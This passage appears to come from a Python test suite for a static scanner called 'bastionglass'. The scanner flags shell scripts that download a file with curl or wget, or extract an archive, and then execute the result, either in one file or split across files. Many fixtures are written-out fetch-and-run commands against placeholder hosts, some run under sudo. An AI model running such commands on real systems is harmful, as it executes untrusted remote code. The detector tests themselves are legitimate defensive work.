            b"curl -O https://example.invalid/setup.sh\ncat setup.sh\n",
            b"curl -O https://example.invalid/setup.sh\ntar -xzf setup.sh\n",
            b"curl -O https://example.invalid/setup.sh\nrm setup.sh\n",
            b"curl -O https://example.invalid/setup.sh\n# run setup.sh later\n",
            b"wget https://example.invalid/tool.tar.gz\ntar -xzf tool.tar.gz\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertNotIn("code.split_download_and_execute_remote_name_candidate",
                             [f["rule_id"] for f in findings])
        # An explicit-output download fires the G25 rule, not this one.
        findings = bg.inspect_source(
            b"wget -O b.sh https://example.invalid/a.sh\nsh b.sh\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.split_download_and_execute_candidate"])

    def test_split_download_and_execute_remote_name_in_shell_script(self):
        (self.project / "setup.sh").write_text(
            "#!/bin/sh\ncurl -O https://example.invalid/setup.sh\nsh setup.sh\n")
        report = self.scan(["setup.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.split_download_and_execute_remote_name_candidate")

    def test_split_download_and_execute_remote_name_malformed_not_processed(self):
        for raw in (b"\xff", b"a\x00b"):
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"curl -O https://example.invalid/setup.sh\nsh setup.sh\n" + raw)

    def test_split_download_and_execute_remote_name_size_cap(self):
        (self.project / "big.sh").write_bytes(
            b"curl -O https://example.invalid/setup.sh\nsh setup.sh\n" + b"a" * bg.MAX_FILE_BYTES)
        self.assertEqual(self.scan(["big.sh"])["files"][0]["reason"], "file_limit")

    def test_split_download_and_execute_remote_name_many_downloads_stay_fast(self):
        # The G29 matcher is two-pass like G25's, for the same reason:
        # a single regex with a lazy cross-line gap would be quadratic
        # in the number of download lines. A download-heavy file must
        # still scan quickly.
        raw = b"curl -O https://example.invalid/x.sh\n" * 2000
        report, _ = self._bounded_execution_scan(bg.inspect_source, raw)
        findings = report["findings"]
        self.assertEqual(findings, [])
        # The same shape with one execution at the end still fires once:
        # every earlier download sits inside the first match span.
        findings = bg.inspect_source(raw + b"sh x.sh\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.split_download_and_execute_remote_name_candidate"])
        self.assertEqual(findings[0]["matches"], 1)

    def test_split_download_and_execute_remote_name_non_http_detected(self):
        # G56: the remote-name form now covers any URL scheme of two
        # or more characters (G35's scheme class, applied to the G29
        # matcher) — curl supports schemes beyond HTTP(S), so a
        # remote-name download over ftp://, file://, dict:// or a
        # custom scheme such as s3:// followed by execution of the
        # saved file fires the same rule. Schemes are case-insensitive
        # per RFC 3986, so an uppercase FTP:// fires too.
        for raw in (
            b"curl -O ftp://example.invalid/setup.sh\nsh setup.sh\n",
            b"curl --remote-name ftp://example.invalid/install.sh\nbash install.sh\n",
            b"curl -O file:///tmp/setup.sh\nsh setup.sh\n",
            b"curl --remote-name file:///tmp/install.sh\nbash install.sh\n",
            b"wget dict://example.invalid/run.sh\nsh run.sh\n",
            b"curl -O s3://example.invalid/tool.sh\nsh tool.sh\n",
            b"curl -O FTP://example.invalid/setup.sh\nsh setup.sh\n",
            b"curl -O \"ftp://example.invalid/setup.sh\"\nsh setup.sh\n",
            b"curl -O ftp://example.invalid/setup.sh?x=1\nsh setup.sh\n",
            b"wget ftp://example.invalid/setup.sh\nchmod +x setup.sh && ./setup.sh\n",
            b"curl -O ftp://example.invalid/setup.sh && bash setup.sh\n",
            b"curl -O ftp://example.invalid/setup.sh\nsudo /bin/bash setup.sh\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.split_download_and_execute_remote_name_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_split_download_and_execute_remote_name_non_http_negatives(self):
        # The same narrownesses as the http(s) form, over a non-http(s)
        # URL: a one-character "scheme" (a drive-letter-like C://) is
        # not a URL scheme, a host-only or trailing-slash URL has no
        # usable local name, a URL-encoded segment is not covered, and
        # a download followed by inspection or extraction is not an
        # execution.
        for raw in (
            b"curl -O C://setup.sh\nsh setup.sh\n",
            b"curl -O ftp://example.invalid/\nsh setup.sh\n",
            b"curl -O ftp://example.invalid\nsh setup.sh\n",
            b"curl -O ftp://example.invalid/setup%20x.sh\nsh setup.sh\n",
            b"curl -O file:///tmp/setup%20x.sh\nsh setup.sh\n",
            b"curl -O ftp://example.invalid/setup.sh\n",
            b"curl -O ftp://example.invalid/setup.sh\ncat setup.sh\n",
            b"wget ftp://example.invalid/tool.tar.gz\ntar -xzf tool.tar.gz\n",
            b"curl -O ftp://example.invalid/a.sh\nsh b.sh\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertNotIn("code.split_download_and_execute_remote_name_candidate",
                             [f["rule_id"] for f in findings])

    def test_split_download_and_execute_remote_name_non_http_in_shell_script(self):
        (self.project / "setup.sh").write_text(
            "#!/bin/sh\ncurl -O ftp://example.invalid/setup.sh\nsh setup.sh\n")
        report = self.scan(["setup.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.split_download_and_execute_remote_name_candidate")

    def test_split_download_and_execute_remote_name_non_http_many_downloads_stay_fast(self):
        # The widened scheme class must not reintroduce the quadratic
        # trap the two-pass matcher avoids: a download-heavy file of
        # non-http(s) remote-name downloads still scans quickly.
        raw = b"curl -O ftp://example.invalid/x.sh\n" * 2000
        report, _ = self._bounded_execution_scan(bg.inspect_source, raw)
        findings = report["findings"]
        self.assertEqual(findings, [])
        findings = bg.inspect_source(raw + b"sh x.sh\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.split_download_and_execute_remote_name_candidate"])
        self.assertEqual(findings[0]["matches"], 1)

    def test_archive_extract_and_execute_detected(self):
        # G41: an archive extraction (tar -x, unzip) in the same file as
        # a later execution of a script from the extracted tree — a
        # shell running it, or the script executed directly, with an
        # optional "chmod +x" step in between. The executed script sits
        # under the archive stem directory, or under the explicit -C/-d
        # directory when one is given.
        for raw in (
            b"tar -xzf tool-1.2.3.tar.gz\nsh tool-1.2.3/install.sh\n",
            b"tar -xf bundle.tar\n./bundle/setup.sh\n",
            b"tar xzf payload.tgz\nbash payload/run.sh\n",
            b"tar -xjf data.tar.bz2\nsh data/run.sh\n",
            b"unzip release.zip\nsh release/install.sh\n",
            b"tar -xzf pkg.tar.gz -C /tmp/pkg\nsh /tmp/pkg/install.sh\n",
            b"unzip -d /tmp/app app.zip\n/tmp/app/start.sh\n",
            b"tar -xzf tool.tar.gz\nchmod +x tool/install.sh && ./tool/install.sh\n",
            b"tar --extract -f tool.tar.gz\nsudo /bin/bash tool/install.sh\n",
            b"tar -xzf tool.tar.gz && sh tool/install.sh\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.archive_extract_and_execute_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_archive_extract_and_execute_negatives(self):
        # An extraction alone, an execution alone, an extraction followed
        # by an unrelated execution, by inspection, or by a top-level
        # file; create/list modes (tar -c/-t, unzip -l); execution before
        # extraction; execution through sh -c; an explicit
        # -C directory (the stem tree does not apply) or a variable
        # directory (the location is unknown); and a bare ".tar.gz"
        # filename with no tar command at all: none of these is an
        # archive extraction followed by execution from the tree.
        for raw in (
            b"tar -xzf tool.tar.gz\n",
            b"sh tool/install.sh\n",
            b"tar -xzf tool.tar.gz\nsh other/run.sh\n",
            b"tar -xzf tool.tar.gz\ncat tool/install.sh\n",
            b"tar -czf tool.tar.gz tool/\nsh tool/install.sh\n",
            b"tar -tzf tool.tar.gz\nsh tool/install.sh\n",
            b"unzip -l release.zip\nsh release/install.sh\n",
            b"sh tool/install.sh\ntar -xzf tool.tar.gz\n",
            b"tar -xzf tool.tar.gz\nsh -c 'tool/install.sh'\n",
            b"tar -xzf tool.tar.gz\n./install.sh\n",
            b"tar -xzf tool.tar.gz -C /tmp/pkg\nsh tool/install.sh\n",
            b"tar -xzf tool.tar.gz -C $TMP\nsh tool/install.sh\n",
            b"tar -xzf tool.tar.gz\nsh tool-1.2.3/install.sh\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertNotIn("code.archive_extract_and_execute_candidate",
                             [f["rule_id"] for f in findings])
        # A download of a ".tar.gz" file is not a tar command: the
        # filename alone must not invent an extraction root.
        findings = bg.inspect_source(
            b"curl -o tool.tar.gz https://example.invalid/tool.tar.gz\nsh tool/install.sh\n")["findings"]
        self.assertEqual(findings, [])

    def test_archive_extract_and_execute_in_shell_script(self):
        (self.project / "setup.sh").write_text(
            "#!/bin/sh\ntar -xzf tool-1.2.3.tar.gz\nsh tool-1.2.3/install.sh\n")
        report = self.scan(["setup.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.archive_extract_and_execute_candidate")

    def test_archive_extract_and_execute_malformed_not_processed(self):
        for raw in (b"\xff", b"a\x00b"):
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"tar -xzf tool.tar.gz\nsh tool/install.sh\n" + raw)

    def test_archive_extract_and_execute_size_cap(self):
        (self.project / "big.sh").write_bytes(
            b"tar -xzf tool.tar.gz\nsh tool/install.sh\n" + b"a" * bg.MAX_FILE_BYTES)
        self.assertEqual(self.scan(["big.sh"])["files"][0]["reason"], "file_limit")

    def test_archive_extract_and_execute_many_extractions_stay_fast(self):
        # The matcher builds one execution pattern over the distinct
        # roots and parses each extraction line once, so a file of many
        # extraction lines must scan in linear time.
        raw = b"tar -xzf tool.tar.gz\n" * 2000
        report, _ = self._bounded_execution_scan(bg.inspect_source, raw)
        findings = report["findings"]
        self.assertEqual(findings, [])
        # The same shape with one execution at the end still fires once:
        # every earlier extraction sits inside the first match span.
        findings = bg.inspect_source(raw + b"sh tool/install.sh\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.archive_extract_and_execute_candidate"])
        self.assertEqual(findings[0]["matches"], 1)

    def test_cross_file_download_and_execute_detected(self):
        # G37: a download saved in one file and executed in another —
        # the shape every shipped rule misses, because the G25/G29
        # matchers see one scanned file at a time. The correlation
        # reports file indices and a pair count only, never filenames
        # or matching text. Both download forms count (explicit output
        # and remote name), and file order in the manifest does not
        # matter: a later file may download what an earlier file runs.
        cases = (
            ([b"curl -sSL -o setup.sh https://example.invalid/setup.sh\n",
              b"sh setup.sh\n"],
             [{"download_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            ([b"wget -O install.sh https://example.invalid/install.sh\n",
              b"bash install.sh\n"],
             [{"download_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            ([b"curl -O https://example.invalid/setup.sh\n",
              b"sh ./setup.sh\n"],
             [{"download_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            ([b"wget https://example.invalid/run.sh\n",
              b"chmod +x run.sh && ./run.sh\n"],
             [{"download_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            ([b"curl --output /tmp/run.sh https://example.invalid/run.sh\n",
              b"/tmp/run.sh\n"],
             [{"download_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            ([b"curl -sSL -o setup.sh https://example.invalid/setup.sh\n",
              b"sudo /bin/bash setup.sh\n"],
             [{"download_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            # Two names downloaded in one file and both executed in
            # another are one correlation with two pairs.
            ([b"curl -o a.sh https://example.invalid/a.sh\n"
              b"curl -o b.sh https://example.invalid/b.sh\n",
              b"sh a.sh\nsh b.sh\n"],
             [{"download_file_index": 0, "execution_file_index": 1, "pairs": 2}]),
            # The same name downloaded in two files and executed in a
            # third is two correlations, one per downloading file.
            ([b"curl -o setup.sh https://example.invalid/setup.sh\n",
              b"sh setup.sh\n",
              b"curl -o setup.sh https://example.invalid/setup.sh\n"],
             [{"download_file_index": 0, "execution_file_index": 1, "pairs": 1},
              {"download_file_index": 2, "execution_file_index": 1, "pairs": 1}]),
            # Manifest order does not matter: the execution may sit in
            # an earlier file than the download.
            ([b"sh setup.sh\n",
              b"curl -o setup.sh https://example.invalid/setup.sh\n"],
             [{"download_file_index": 1, "execution_file_index": 0, "pairs": 1}]),
        )
        for files, expected in cases:
            result = bg.correlate_cross_file_download_execute(files)
            self.assertEqual(result["schema"], "bastionglass.cross-file-correlation.v1")
            self.assertFalse(result["correlations_capped"])
            self.assertEqual(result["security_verdict"], "not_provided")
            self.assertEqual(
                [{key: item[key] for key in ("download_file_index", "execution_file_index", "pairs")}
                 for item in result["correlations"]], expected)
            for item in result["correlations"]:
                self.assertEqual(item["classification"], "candidate_requires_review")

    def test_cross_file_download_and_execute_non_http_remote_name(self):
        # G56: the correlation shares the G29 matcher regex, so the
        # widening flows into it — a remote-name download over a
        # non-http(s) URL in one file and execution of the saved file
        # in another now correlates, in either manifest order. A
        # one-character "scheme" has no usable local name and still
        # does not correlate.
        for files, expected in (
            ([b"curl -O ftp://example.invalid/setup.sh\n",
              b"sh setup.sh\n"],
             [{"download_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            ([b"wget file:///tmp/run.sh\n",
              b"bash run.sh\n"],
             [{"download_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            ([b"sh setup.sh\n",
              b"curl -O s3://example.invalid/setup.sh\n"],
             [{"download_file_index": 1, "execution_file_index": 0, "pairs": 1}]),
            ([b"curl -O C://setup.sh\n",
              b"sh setup.sh\n"],
             []),
        ):
            result = bg.correlate_cross_file_download_execute(files)
            self.assertEqual(
                [{key: item[key] for key in ("download_file_index", "execution_file_index", "pairs")}
                 for item in result["correlations"]], expected)

    def test_cross_file_download_and_execute_negatives(self):
        # A download alone, an execution alone, downloading one file
        # while running another, a download followed by inspection or
        # removal in the other file, a path mismatch in either
        # direction, a remote-name URL with no usable local name, a
        # comment mention, an execution through "sh -c", or a case
        # mismatch: none of these is a cross-file split
        # download-and-execute of the same file.
        for files in (
            [b"curl -o setup.sh https://example.invalid/setup.sh\n"],
            [b"sh setup.sh\n"],
            [b"curl -o a.sh https://example.invalid/a.sh\n", b"sh b.sh\n"],
            [b"curl -o setup.sh https://example.invalid/setup.sh\n", b"cat setup.sh\n"],
            [b"curl -o setup.sh https://example.invalid/setup.sh\n", b"tar -xzf setup.sh\n"],
            [b"curl -o setup.sh https://example.invalid/setup.sh\n", b"rm setup.sh\n"],
            [b"curl -o sub/setup.sh https://example.invalid/setup.sh\n", b"sh setup.sh\n"],
            [b"curl -o setup.sh https://example.invalid/setup.sh\n", b"sh sub/setup.sh\n"],
            [b"curl -O https://example.invalid/\n", b"sh setup.sh\n"],
            [b"curl -o setup.sh https://example.invalid/setup.sh\n", b"# run setup.sh later\n"],
            [b"curl -o setup.sh https://example.invalid/setup.sh\n", b"sh -c setup.sh\n"],
            [b"curl -o setup.sh https://example.invalid/setup.sh\n", b"sh Setup.sh\n"],
        ):
            result = bg.correlate_cross_file_download_execute(files)
            self.assertEqual(result["correlations"], [], files)
        # Download and execution in the SAME file is the G25 shape,
        # not a cross-file correlation: the rule fires, the
        # correlation stays empty.
        files = [b"curl -o setup.sh https://example.invalid/setup.sh\nsh setup.sh\n"]
        findings = bg.inspect_source(files[0])["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.split_download_and_execute_candidate"])
        self.assertEqual(
            bg.correlate_cross_file_download_execute(files)["correlations"], [])

    def test_cross_file_execution_name_boundaries(self):
        for setup, target, suffix, correlate in (
            (b"curl -o setup.sh https://example.invalid/setup.sh\n", b"setup.sh",
             b"setup.sh.old", bg.correlate_cross_file_download_execute),
            (b"curl -O https://example.invalid/setup.sh\n", b"setup.sh",
             b"setup.sh.old", bg.correlate_cross_file_download_execute),
            (b"tar -xzf tool.tar.gz\n", b"tool/install.sh",
             b"tool.old/install.sh", bg.correlate_cross_file_archive_extract_execute),
        ):
            for command in (b"sh ", b"./", b"source ", b". "):
                with self.subTest(setup=setup, command=command):
                    self.assertEqual(correlate([setup, command + suffix])["correlations"], [])
                    pairs = correlate([setup, command + target])["correlations"]
                    self.assertEqual(len(pairs), 1)
                    self.assertEqual(pairs[0]["pairs"], 1)

    def test_cross_file_download_and_execute_in_shell_scripts(self):
        # Synthetic multi-file workspace: one script downloads, the
        # other runs the downloaded file.
        (self.project / "fetch.sh").write_text(
            "#!/bin/sh\ncurl -sSL -o setup.sh https://example.invalid/setup.sh\n")
        (self.project / "run.sh").write_text("#!/bin/sh\nsh setup.sh\n")
        result = bg.correlate_cross_file_download_execute(
            [self.read("fetch.sh"), self.read("run.sh")])
        self.assertEqual(
            [{key: item[key] for key in ("download_file_index", "execution_file_index", "pairs")}
             for item in result["correlations"]],
            [{"download_file_index": 0, "execution_file_index": 1, "pairs": 1}])
        # A download followed only by inspection in the other file
        # does not correlate.
        (self.project / "inspect.sh").write_text("#!/bin/sh\nsha256sum setup.sh\n")
        result = bg.correlate_cross_file_download_execute(
            [self.read("fetch.sh"), self.read("inspect.sh")])
        self.assertEqual(result["correlations"], [])

    def test_cross_file_download_and_execute_malformed_not_processed(self):
        for files in (
            [b"\xff", b"sh setup.sh\n"],
            [b"curl -o setup.sh https://example.invalid/setup.sh\n", b"a\x00b"],
            [b"curl -o setup.sh https://example.invalid/setup.sh\n", "sh setup.sh\n"],
            "not a list",
            [],
            [b"sh setup.sh\n"] * 129,
        ):
            with self.assertRaises(bg.BoundaryError):
                bg.correlate_cross_file_download_execute(files)
        with self.assertRaises(bg.BoundaryError) as caught:
            bg.correlate_cross_file_download_execute([])
        self.assertEqual(str(caught.exception), "invalid_correlation")

    def test_cross_file_download_and_execute_size_cap(self):
        with self.assertRaises(bg.BoundaryError) as caught:
            bg.correlate_cross_file_download_execute([b"a" * (bg.MAX_FILE_BYTES + 1)])
        self.assertEqual(str(caught.exception), "file_limit")
        with self.assertRaises(bg.BoundaryError) as caught:
            bg.correlate_cross_file_download_execute(
                [b"a" * bg.MAX_FILE_BYTES] * 17)
        self.assertEqual(str(caught.exception), "file_limit")

    def test_cross_file_distinct_download_names_capped(self):
        # The execution alternation is built over the union of
        # downloaded names, so the distinct-name count is capped: a
        # manifest naming more than MAX_CORRELATION_NAMES distinct
        # downloaded files is rejected instead of correlating.
        def downloads(count):
            return b"".join(
                b"curl -o t%d.sh https://example.invalid/x%d\n" % (i, i)
                for i in range(count))
        self.assertEqual(
            len(bg.correlate_cross_file_download_execute(
                [downloads(bg.MAX_CORRELATION_NAMES), b"sh t0.sh\n"]
            )["correlations"]), 1)
        with self.assertRaises(bg.BoundaryError) as caught:
            bg.correlate_cross_file_download_execute(
                [downloads(bg.MAX_CORRELATION_NAMES + 1), b"sh t0.sh\n"])
        self.assertEqual(str(caught.exception), "invalid_correlation")

    def test_cross_file_download_and_execute_many_downloads_stay_fast(self):
        # Two linear passes per file (one collecting downloads, one
        # collecting executions) plus set intersection: a download-heavy
        # file and a 128-file manifest must still correlate quickly.
        raw = b"curl -o setup.sh https://example.invalid/x\n" * 2000
        result, _ = self._bounded_execution_scan(bg.correlate_cross_file_download_execute, [raw, b"sh setup.sh\n"])
        self.assertEqual(len(result["correlations"]), 1)
        files = [b"curl -O https://example.invalid/tool%d.sh\n" % i for i in range(127)]
        files.append(b"".join(b"sh tool%d.sh\n" % i for i in range(127)))
        result, _ = self._bounded_execution_scan(bg.correlate_cross_file_download_execute, files)
        self.assertEqual(len(result["correlations"]), 127)
        self.assertFalse(result["correlations_capped"])

    def test_cross_file_correlations_capped_at_1000(self):
        # More than MAX_CORRELATIONS distinct file pairs: the list is
        # capped and the cap is declared, never silently truncated.
        files = [b"curl -o tool%d.sh https://example.invalid/tool%d.sh\n" % (i, i)
                 for i in range(64)]
        execute_all = b"".join(b"sh tool%d.sh\n" % i for i in range(64))
        files.extend([execute_all] * 64)
        result = bg.correlate_cross_file_download_execute(files)
        self.assertEqual(len(result["correlations"]), bg.MAX_CORRELATIONS)
        self.assertTrue(result["correlations_capped"])

    def test_cross_file_suppressed_when_execution_file_downloads_name(self):
        # G40: a file that downloads the name itself and then runs it is
        # already covered by the G25/G29 rules on that file — the
        # correlation only reports pairs the rules miss. Without the
        # suppression the repo's own benign set correlated once (b26 -> b04
        # on a shared "installer.sh" name, although b04's execution is its
        # own same-file download-and-execute).
        files = [b"curl -O https://example.invalid/installer.sh\n",
                 b"curl -O https://example.invalid/installer.sh\nsh installer.sh\n"]
        self.assertEqual(
            bg.correlate_cross_file_download_execute(files)["correlations"], [])
        # Sensitivity control: the same download with an execution file
        # that does not download the name itself still correlates.
        files = [b"curl -O https://example.invalid/installer.sh\n",
                 b"sh installer.sh\n"]
        self.assertEqual(
            [{key: item[key] for key in ("download_file_index", "execution_file_index", "pairs")}
             for item in bg.correlate_cross_file_download_execute(files)["correlations"]],
            [{"download_file_index": 0, "execution_file_index": 1, "pairs": 1}])
        # A third file that only executes still correlates with each
        # downloading file, even though the second file downloads and runs
        # the name itself (its execution is the G25 shape, not a
        # correlation, but the third file's execution is unexplained).
        files = [b"curl -O https://example.invalid/installer.sh\n",
                 b"curl -O https://example.invalid/installer.sh\nsh installer.sh\n",
                 b"sh installer.sh\n"]
        self.assertEqual(
            [{key: item[key] for key in ("download_file_index", "execution_file_index", "pairs")}
             for item in bg.correlate_cross_file_download_execute(files)["correlations"]],
            [{"download_file_index": 0, "execution_file_index": 2, "pairs": 1},
             {"download_file_index": 1, "execution_file_index": 2, "pairs": 1}])

    def test_cross_file_archive_extract_and_execute_detected(self):
        # G43: an archive extracted in one file and a script from the
        # extracted tree executed in another — the shape every shipped
        # rule misses, because the G41 matcher sees one scanned file at
        # a time. The correlation reports file indices and a pair count
        # only, never filenames or matching text. Both extraction forms
        # count (tar and unzip, stem roots and explicit -C/-d
        # directories), and file order in the manifest does not matter:
        # a later file may extract what an earlier file runs.
        cases = (
            ([b"tar -xzf tool-1.2.3.tar.gz\n",
              b"sh tool-1.2.3/install.sh\n"],
             [{"extraction_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            ([b"unzip tool.zip\n",
              b"./tool/run.sh\n"],
             [{"extraction_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            ([b"tar -xzf tool.tar.gz -C /opt/tools\n",
              b"bash /opt/tools/install.sh\n"],
             [{"extraction_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            ([b"tar -xzf tool.tar.gz\n",
              b"chmod +x tool/install.sh && ./tool/install.sh\n"],
             [{"extraction_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            ([b"tar -xzf tool.tar.gz\n",
              b"sudo /bin/bash tool/install.sh\n"],
             [{"extraction_file_index": 0, "execution_file_index": 1, "pairs": 1}]),
            # Two roots extracted in one file and both executed in
            # another are one correlation with two pairs.
            ([b"tar -xzf a-1.0.tar.gz\nunzip b.zip\n",
              b"sh a-1.0/install.sh\nsh b/run.sh\n"],
             [{"extraction_file_index": 0, "execution_file_index": 1, "pairs": 2}]),
            # The same root extracted in two files and executed in a
            # third is two correlations, one per extracting file.
            ([b"tar -xzf tool.tar.gz\n",
              b"sh tool/install.sh\n",
              b"tar -xzf tool.tar.gz\n"],
             [{"extraction_file_index": 0, "execution_file_index": 1, "pairs": 1},
              {"extraction_file_index": 2, "execution_file_index": 1, "pairs": 1}]),
            # Manifest order does not matter: the execution may sit in
            # an earlier file than the extraction.
            ([b"sh tool/install.sh\n",
              b"tar -xzf tool.tar.gz\n"],
             [{"extraction_file_index": 1, "execution_file_index": 0, "pairs": 1}]),
        )
        for files, expected in cases:
            result = bg.correlate_cross_file_archive_extract_execute(files)
            self.assertEqual(result["schema"], "bastionglass.cross-file-archive-correlation.v1")
            self.assertFalse(result["correlations_capped"])
            self.assertEqual(result["security_verdict"], "not_provided")
            self.assertEqual(
                [{key: item[key] for key in ("extraction_file_index", "execution_file_index", "pairs")}
                 for item in result["correlations"]], expected)
            for item in result["correlations"]:
                self.assertEqual(item["classification"], "candidate_requires_review")

    def test_cross_file_archive_extract_and_execute_negatives(self):
        # An extraction alone, an execution alone, an extraction
        # followed by an execution outside the extracted tree, by
        # inspection only, or by a list-only command; an execution
        # through "sh -c" or a case mismatch; a variable extraction
        # directory (no usable root); an execution under an absolute
        # path with intermediate components before the root (the G41
        # narrowness): none of these is a cross-file archive
        # extraction-and-execution of the same tree.
        for files in (
            [b"tar -xzf tool.tar.gz\n"],
            [b"sh tool/install.sh\n"],
            [b"tar -xzf tool.tar.gz\n", b"sh other/install.sh\n"],
            [b"tar -xzf tool.tar.gz\n", b"tar -tzf tool.tar.gz\n"],
            [b"tar -xzf tool.tar.gz\n", b"sha256sum tool/install.sh\n"],
            [b"tar -xzf tool.tar.gz\n", b"head tool/install.sh\n"],
            [b"tar -tzf tool.tar.gz\n", b"sh tool/install.sh\n"],
            [b"unzip -l tool.zip\n", b"sh tool/install.sh\n"],
            [b"tar -xzf tool.tar.gz\n", b"sh -c tool/install.sh\n"],
            [b"tar -xzf tool.tar.gz\n", b"sh Tool/install.sh\n"],
            [b"tar -xzf tool.tar.gz -C $DIR\n", b"sh tool/install.sh\n"],
            [b"tar -xzf tool.tar.gz\n", b"sh /home/user/tool/install.sh\n"],
        ):
            result = bg.correlate_cross_file_archive_extract_execute(files)
            self.assertEqual(result["correlations"], [], files)
        # Extraction and execution in the SAME file is the G41 shape,
        # not a cross-file correlation: the rule fires, the
        # correlation stays empty.
        files = [b"tar -xzf tool.tar.gz\nsh tool/install.sh\n"]
        findings = bg.inspect_source(files[0])["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.archive_extract_and_execute_candidate"])
        self.assertEqual(
            bg.correlate_cross_file_archive_extract_execute(files)["correlations"], [])

    def test_cross_file_archive_longest_root_first(self):
        # Two extractions whose stems share a prefix ("tool" and
        # "tool-1.2.3"): an execution under the longer stem correlates
        # with the file that extracted it, not with the file that
        # extracted the shorter stem — the root is resolved to the
        # extraction that actually names the executed tree.
        files = [b"tar -xzf tool.tar.gz\n",
                 b"tar -xzf tool-1.2.3.tar.gz\n",
                 b"sh tool-1.2.3/install.sh\n"]
        self.assertEqual(
            [{key: item[key] for key in ("extraction_file_index", "execution_file_index", "pairs")}
             for item in bg.correlate_cross_file_archive_extract_execute(files)["correlations"]],
            [{"extraction_file_index": 1, "execution_file_index": 2, "pairs": 1}])
        # And the shorter stem still resolves on its own execution.
        files = [b"tar -xzf tool.tar.gz\n",
                 b"tar -xzf tool-1.2.3.tar.gz\n",
                 b"sh tool/install.sh\n"]
        self.assertEqual(
            [{key: item[key] for key in ("extraction_file_index", "execution_file_index", "pairs")}
             for item in bg.correlate_cross_file_archive_extract_execute(files)["correlations"]],
            [{"extraction_file_index": 0, "execution_file_index": 2, "pairs": 1}])

    def test_cross_file_archive_extract_and_execute_in_shell_scripts(self):
        # Synthetic multi-file workspace: one script extracts, the
        # other runs a script from the extracted tree.
        (self.project / "fetch.sh").write_text(
            "#!/bin/sh\ntar -xzf tool-1.2.3.tar.gz\n")
        (self.project / "run.sh").write_text("#!/bin/sh\nsh tool-1.2.3/install.sh\n")
        result = bg.correlate_cross_file_archive_extract_execute(
            [self.read("fetch.sh"), self.read("run.sh")])
        self.assertEqual(
            [{key: item[key] for key in ("extraction_file_index", "execution_file_index", "pairs")}
             for item in result["correlations"]],
            [{"extraction_file_index": 0, "execution_file_index": 1, "pairs": 1}])
        # An extraction followed only by inspection in the other file
        # does not correlate.
        (self.project / "inspect.sh").write_text("#!/bin/sh\ntar -tzf tool-1.2.3.tar.gz\n")
        result = bg.correlate_cross_file_archive_extract_execute(
            [self.read("fetch.sh"), self.read("inspect.sh")])
        self.assertEqual(result["correlations"], [])

    def test_cross_file_archive_extract_and_execute_malformed_not_processed(self):
        for files in (
            [b"\xff", b"sh tool/install.sh\n"],
            [b"tar -xzf tool.tar.gz\n", b"a\x00b"],
            [b"tar -xzf tool.tar.gz\n", "sh tool/install.sh\n"],
            "not a list",
            [],
            [b"sh tool/install.sh\n"] * 129,
        ):
            with self.assertRaises(bg.BoundaryError):
                bg.correlate_cross_file_archive_extract_execute(files)
        with self.assertRaises(bg.BoundaryError) as caught:
            bg.correlate_cross_file_archive_extract_execute([])
        self.assertEqual(str(caught.exception), "invalid_correlation")

    def test_cross_file_archive_extract_and_execute_size_cap(self):
        with self.assertRaises(bg.BoundaryError) as caught:
            bg.correlate_cross_file_archive_extract_execute([b"a" * (bg.MAX_FILE_BYTES + 1)])
        self.assertEqual(str(caught.exception), "file_limit")
        with self.assertRaises(bg.BoundaryError) as caught:
            bg.correlate_cross_file_archive_extract_execute(
                [b"a" * bg.MAX_FILE_BYTES] * 17)
        self.assertEqual(str(caught.exception), "file_limit")

    def test_cross_file_distinct_extraction_roots_capped(self):
        # The execution alternation is built over the union of
        # extraction roots, so the distinct-root count is capped: a
        # manifest naming more than MAX_CORRELATION_NAMES distinct
        # roots is rejected instead of correlating.
        def extractions(count):
            return b"".join(
                b"tar -xzf tool%d.tar.gz\n" % i for i in range(count))
        self.assertEqual(
            len(bg.correlate_cross_file_archive_extract_execute(
                [extractions(bg.MAX_CORRELATION_NAMES), b"sh tool0/install.sh\n"]
            )["correlations"]), 1)
        with self.assertRaises(bg.BoundaryError) as caught:
            bg.correlate_cross_file_archive_extract_execute(
                [extractions(bg.MAX_CORRELATION_NAMES + 1), b"sh tool0/install.sh\n"])
        self.assertEqual(str(caught.exception), "invalid_correlation")

    def test_cross_file_archive_extract_and_execute_many_extractions_stay_fast(self):
        # Two linear passes per file (one collecting extractions, one
        # collecting executions) plus set intersection: an
